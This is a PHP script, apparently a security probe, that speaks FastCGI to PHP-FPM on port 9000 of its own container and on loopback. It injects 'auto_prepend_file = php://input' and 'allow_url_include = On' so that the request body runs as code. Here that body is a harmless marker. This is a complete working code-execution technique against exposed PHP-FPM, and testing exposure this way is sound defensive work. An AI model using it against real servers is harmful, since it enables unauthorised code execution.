<?php
// Minimal FastCGI client. Sends one responder request to PHP-FPM that names an
// existing script and carries PHP_VALUE / PHP_ADMIN_VALUE overrides, once to
// the container's routable address and once to loopback, and prints what came
// back. The request body is a side-effect-free expression.

const FCGI_BEGIN_REQUEST = 1;
const FCGI_END_REQUEST = 3;
const FCGI_PARAMS = 4;
const FCGI_STDIN = 5;
const FCGI_STDOUT = 6;

function record(int $type, string $content): string
{
    return pack('CCnnCC', 1, $type, 1, strlen($content), 0, 0) . $content;
}

function pair(string $name, string $value): string
{
    $len = fn(int $n) => $n < 128 ? chr($n) : pack('N', $n | 0x80000000);
    return $len(strlen($name)) . $len(strlen($value)) . $name . $value;
}

function attempt(string $host): string
{
    $body = '<?php echo "vs-fcgi:" . md5("vs-fpm-" . (7 * 191)) . ":" . php_sapi_name(); exit;';
    $params = pair('SCRIPT_FILENAME', '/usr/local/lib/php/PEAR.php')
        . pair('REQUEST_METHOD', 'POST')
        . pair('CONTENT_TYPE', 'text/plain')
        . pair('CONTENT_LENGTH', (string) strlen($body))
        . pair('PHP_VALUE', 'auto_prepend_file = php://input')
        . pair('PHP_ADMIN_VALUE', 'allow_url_include = On');
    $request = record(FCGI_BEGIN_REQUEST, pack('nCx5', 1, 0))
        . record(FCGI_PARAMS, $params)
        . record(FCGI_PARAMS, '')
        . record(FCGI_STDIN, $body)
        . record(FCGI_STDIN, '');

    $sock = @stream_socket_client("tcp://$host:9000", $errno, $errstr, 5);
    if ($sock === false) {
        return 'connect=refused';
    }
    stream_set_timeout($sock, 5);
    @fwrite($sock, $request);

    $raw = '';
    while (!feof($sock)) {
        $chunk = fread($sock, 8192);
        if ($chunk === false || $chunk === '') {
            if (stream_get_meta_data($sock)['timed_out']) {
                fclose($sock);
                return 'connect=accepted reply=timeout';
            }
            continue;
        }
        $raw .= $chunk;
    }
    fclose($sock);
    if ($raw === '') {
        return 'connect=accepted reply=none';
    }

    $stdout = '';
    $ended = 'no';
    for ($off = 0; $off + 8 <= strlen($raw);) {
        $h = unpack('Cversion/Ctype/nid/nlength/Cpadding/Creserved', substr($raw, $off, 8));
        $content = substr($raw, $off + 8, $h['length']);
        if ($h['type'] === FCGI_STDOUT) {
            $stdout .= $content;
        } elseif ($h['type'] === FCGI_END_REQUEST) {
            $ended = 'yes';
        }
        $off += 8 + $h['length'] + $h['padding'];
    }
    $eval = preg_match('/vs-fcgi:([0-9a-f]{32}:[a-z0-9-]+)/', $stdout, $m) ? $m[1] : 'none';
    return "connect=accepted reply=fastcgi end-request=$ended eval=$eval";
}

$routable = gethostbyname(gethostname());
if ($routable === '' || str_starts_with($routable, '127.')) {
    fwrite(STDERR, "no routable address\n");
    exit(2);
}
echo 'routable: ', attempt($routable), "\n";
echo 'loopback: ', attempt('127.0.0.1'), "\n";
